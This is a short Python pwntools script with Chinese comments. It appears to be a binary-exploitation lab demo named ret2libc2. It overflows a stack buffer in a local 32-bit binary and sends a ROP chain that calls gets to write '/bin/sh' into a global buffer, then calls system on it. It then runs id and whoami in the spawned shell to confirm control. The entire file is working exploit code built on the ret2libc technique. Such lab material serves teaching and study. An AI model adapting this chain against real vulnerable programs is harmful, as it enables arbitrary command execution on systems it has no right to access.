#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc2 演示：gets(buf2) 写 /bin/sh，再 system(buf2)，输出干净。"""
from pwn import *
import os
import time

context(arch='i386', os='linux', log_level='error')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2libc2')
GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX = 0x0804843d
BUF2 = 0x0804a080
OFFSET = 0x6c + 4


def main():
    payload  = b'A' * OFFSET
    payload += p32(GETS_PLT) + p32(POP_EBX) + p32(BUF2)
    payload += p32(SYSTEM_PLT) + p32(0xdeadbeef) + p32(BUF2)

    sh = process(BIN)
    sh.sendline(payload)
    time.sleep(0.3)                 # 让 main 的 gets 先读完
    sh.sendline(b'/bin/sh')         # ROP 里的 gets 读这一行
    time.sleep(0.5)
    sh.sendline(b'echo; echo "uid=$(id -u)($(id -un))"; whoami; uname -m; echo __PWNED__')
    print(sh.recvrepeat(2).decode(errors='replace'))
    sh.close()


if __name__ == '__main__':
    main()
